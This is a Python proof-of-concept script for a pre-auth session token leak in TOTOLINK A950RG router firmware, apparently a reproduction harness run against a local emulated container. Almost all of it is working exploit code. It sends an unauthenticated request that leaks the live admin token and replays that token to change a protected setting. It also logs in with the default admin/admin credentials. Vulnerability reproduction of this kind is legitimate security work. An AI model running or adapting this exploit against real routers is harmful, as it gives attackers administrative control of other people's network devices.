#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116507 -- TOTOLINK A950RG pre-auth session token disclosure.

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104, web_cste/cgi-bin/cstecgi.cgi
backed by lib/cste_modules/global.so.

The bug: the auth gate in cstecgi.cgi whitelists `setting/getLanguageCfg` (no
token required).  The handler in global.so (@0x630C) answers with a JSON
document that includes

    "token": "<contents of /tmp/cookie_key>"

i.e. the device's LIVE administrative session token, to any client that has
not authenticated.  `setting/getLanguageCfg` is meant to be a public
bootstrap call (login page needs language strings), but it leaks the token
that the rest of the API requires.

Chain:
  1. an administrator logs in  (setting/loginAuth, admin/admin) -> device
     creates /tmp/cookie_key = 32 hex chars (the live session token)
  2. ANY unauthenticated client POSTs {"topicurl":"setting/getLanguageCfg"}
     -> response carries "token": "<that exact 32 hex value>"
  3. the attacker replays the stolen token against a non-whitelisted handler
     (setting/setDeviceName) -> accepted; a wrong token is rejected with
     {"errcode":-1,"errmsg":"token invalid"}

Prerequisite (honest): the leak is a *live session* token, so an admin must
have logged in at least once (cookie_key exists).  A freshly booted device
with no login yet returns "token": "".

Usage:
    python3 poc/cve_2026_116507.py --target 127.0.0.1:18097 \
        [--container a950rg-116507]

Exit code 0 only on PASS.  Last stdout line: REPRO_VERDICT: PASS|FAIL <ev>.
"""
import argparse
import json
import re
import socket
import subprocess
import sys
import urllib.error
import urllib.request

CGI = "/cgi-bin/cstecgi.cgi"
DEFAULT_TARGET = "127.0.0.1:18097"
# A non-whitelisted handler: it is NOT in the auth-gate whitelist (only
# loginAuth/getLanguageCfg/getSysStatusCfg/getCrpcConfig/QuickCustom are),
# so it demands the session token.
PROBE_TOPIC = "setting/setDeviceName"
PROBE_NAME = "cve116507probe"
BAD_TOKEN = "00000000000000000000000000000000"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    pass


def target_hostport(s):
    if "://" in s:
        s = s.split("://", 1)[1].rstrip("/")
    if "/" in s:
        s = s.split("/", 1)[0]
    if ":" in s:
        h, p = s.rsplit(":", 1)
        if p.isdigit():
            return h, int(p)
        return s, 80
    return s, 80


def http_post(host, port, body, timeout=15.0):
    """POST one JSON body to cstecgi.cgi over the lighttpd HTTP surface.

    Probe through the real socket (no proxy, host loopback).  Returns (status,
    body_text).  Errors are surfaced as OSError/HTTPError so the caller can
    report a clean FAIL.
    """
    data = body.encode("utf-8") if isinstance(body, str) else body
    url = "http://%s:%d%s" % (host, port, CGI)
    req = urllib.request.Request(
        url, data=data, method="POST",
        headers={"Content-Type": "text/plain", "Connection": "close"})
    # never go through the host's http_proxy
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def parse_json_tolerant(text):
    """cstecgi.cgi emits tabs between keys and values; json.loads handles
    whitespace fine, but tolerate a trailing byte or two."""
    t = text.strip()
    try:
        return json.loads(t)
    except Exception:
        m = re.search(r"\{.*\}", t, re.S)
        if m:
            try:
                return json.loads(m.group(0))
            except Exception:
                pass
    return None


def container_cookie_key(container):
    """Read /fw/var/tmp/cookie_key from the container (the chroot's
    /tmp/cookie_key, since /fw/tmp -> /var/tmp).  Returns '' if unreadable."""
    if not container:
        return ""
    try:
        r = subprocess.run(["docker", "exec", container, "cat",
                            "/fw/var/tmp/cookie_key"],
                           capture_output=True, timeout=20)
    except Exception:
        return ""
    if r.returncode != 0:
        return ""
    return r.stdout.decode("latin1").strip()


def is_hex32(s):
    return bool(re.fullmatch(r"[0-9a-fA-F]{32}", s or ""))


def rejected(resp):
    """Did the handler refuse the request because of the token?"""
    if resp is None:
        return False
    if resp.get("errcode") == -1 and "token" in str(resp.get("errmsg", "")).lower():
        return True
    return "token invalid" in json.dumps(resp, ensure_ascii=False).lower()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default=DEFAULT_TARGET,
                    help="host:port of the device HTTP surface (default %s)" % DEFAULT_TARGET)
    ap.add_argument("--container", default="",
                    help="docker container name; if given, the leaked token is "
                         "cross-checked against /fw/var/tmp/cookie_key")
    ap.add_argument("--timeout", type=float, default=15.0)
    args = ap.parse_args()

    host, port = target_hostport(args.target)
    ev = []
    print("CVE-2026-116507 TOTOLINK A950RG pre-auth session token disclosure")
    print("target = http://%s:%d%s" % (host, port, CGI))

    # --- step 0: reachability -------------------------------------------
    try:
        st, body = http_post(host, port, '{"topicurl":"setting/getLanguageCfg"}',
                             timeout=args.timeout)
    except Exception as e:
        print("[0] cannot reach target: %s" % e)
        print("REPRO_VERDICT: FAIL target not reachable: %s" % e)
        return 1
    print("[0] reachable, HTTP %d" % st)

    # --- step 1: simulate an administrator logging in -------------------
    # (the leak is a LIVE session token; the admin must have logged in for
    #  /tmp/cookie_key to exist at all)
    print("[1] setting/loginAuth with default admin/admin (simulating the admin)")
    st, login_body = http_post(
        host, port,
        '{"topicurl":"setting/loginAuth","password":"admin"}',
        timeout=args.timeout)
    login = parse_json_tolerant(login_body)
    print("    HTTP %d  body=%s" % (st, " ".join(login_body.split())[:200]))
    if not (login and ("jump_page" in login or "login_flag" in login or login.get("success"))):
        print("REPRO_VERDICT: FAIL loginAuth did not return a session response: %s"
              % " ".join(login_body.split())[:200])
        return 1

    # the real token on the device (cross-check only; not sent to the target)
    real_key = container_cookie_key(args.container)
    if real_key:
        print("    container /fw/var/tmp/cookie_key = %s" % real_key)

    # --- step 2: unauthenticated getLanguageCfg -> token leak -----------
    print("[2] unauthenticated POST %s WITHOUT token (whitelisted topic)" % CGI)
    leak_body_req = '{"topicurl":"setting/getLanguageCfg"}'
    st, leak_body = http_post(host, port, leak_body_req, timeout=args.timeout)
    leak = parse_json_tolerant(leak_body)
    if not leak:
        print("REPRO_VERDICT: FAIL getLanguageCfg returned no JSON: %s"
              % " ".join(leak_body.split())[:200])
        return 1
    leaked = leak.get("token", "")
    print("    HTTP %d  leaked token = %r" % (st, leaked))
    if not leaked:
        print("REPRO_VERDICT: FAIL getLanguageCfg returned an EMPTY token "
              "(no active admin session -- an admin must log in first)")
        return 1
    if not is_hex32(leaked):
        print("REPRO_VERDICT: FAIL leaked token is not 32 hex chars: %r" % leaked)
        return 1
    ev.append("leaked_token=%s" % leaked)

    if real_key:
        if leaked != real_key:
            print("REPRO_VERDICT: FAIL leaked token != container cookie_key "
                  "(leaked=%s cookie_key=%s)" % (leaked, real_key))
            return 1
        print("    MATCH: leaked token == /fw/var/tmp/cookie_key (the live admin session token)")
        ev.append("cookie_key_match=yes")
    else:
        print("    (no --container given: asserting shape only, 32 hex)")

    # --- step 3: replay the stolen token against a protected handler ----
    print("[3] replaying the stolen token against %s (a protected handler)"
          % PROBE_TOPIC)
    replay_req = json.dumps({"topicurl": PROBE_TOPIC,
                             "deviceName": PROBE_NAME,
                             "token": leaked})
    st, replay_body = http_post(host, port, replay_req, timeout=args.timeout)
    replay = parse_json_tolerant(replay_body)
    print("    HTTP %d  body=%s" % (st, " ".join(replay_body.split())[:240]))
    replay_ok = (st == 200 and replay is not None and not rejected(replay)
                 and replay.get("success") is True)
    if replay_ok:
        ev.append("replay_accepted=yes")
        print("    -> handler ACCEPTED the stolen token (success=true)")
    else:
        print("REPRO_VERDICT: FAIL replay with the stolen token was NOT accepted "
              "(HTTP %d, body=%s)" % (st, " ".join(replay_body.split())[:200]))
        return 1

    # --- step 4: bad-token control --------------------------------------
    print("[4] control: same handler with a WRONG token (must be rejected)")
    bad_req = json.dumps({"topicurl": PROBE_TOPIC,
                          "deviceName": PROBE_NAME,
                          "token": BAD_TOKEN})
    st, bad_body = http_post(host, port, bad_req, timeout=args.timeout)
    bad = parse_json_tolerant(bad_body)
    print("    HTTP %d  body=%s" % (st, " ".join(bad_body.split())[:200]))
    if rejected(bad):
        ev.append("wrong_token_rejected=yes")
        print("    -> wrong token REJECTED (errcode -1 / token invalid) -- proves "
              "the accepted replay was due to the leaked token")
    else:
        print("REPRO_VERDICT: FAIL control with a wrong token was NOT rejected "
              "(HTTP %d, body=%s)" % (st, " ".join(bad_body.split())[:200]))
        return 1

    # --- step 5: no-token control (protected handler) -------------------
    print("[5] control: same handler with NO token field (must be rejected)")
    notok_req = json.dumps({"topicurl": PROBE_TOPIC, "deviceName": PROBE_NAME})
    st, notok_body = http_post(host, port, notok_req, timeout=args.timeout)
    notok = parse_json_tolerant(notok_body)
    print("    HTTP %d  body=%s" % (st, " ".join(notok_body.split())[:200]))
    if rejected(notok):
        ev.append("no_token_rejected=yes")
        print("    -> no-token request REJECTED (the handler is genuinely protected)")
    else:
        print("    (no-token control did not produce token invalid; recorded)")

    # --- evidence dump --------------------------------------------------
    print("[6] evidence")
    print("    request  getLanguageCfg (NO token): %s" % leak_body_req)
    print("    response getLanguageCfg          : %s" % " ".join(leak_body.split()))
    print("    request  replay (stolen token)   : %s" % replay_req)
    print("    response replay                  : %s" % " ".join(replay_body.split()))
    print("    request  bad token               : %s" % bad_req)
    print("    response bad token               : %s" % " ".join(bad_body.split()))

    print("REPRO_VERDICT: PASS unauthenticated getLanguageCfg leaked the live "
          "admin session token and it was accepted by %s (%s)"
          % (PROBE_TOPIC, "; ".join(ev)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
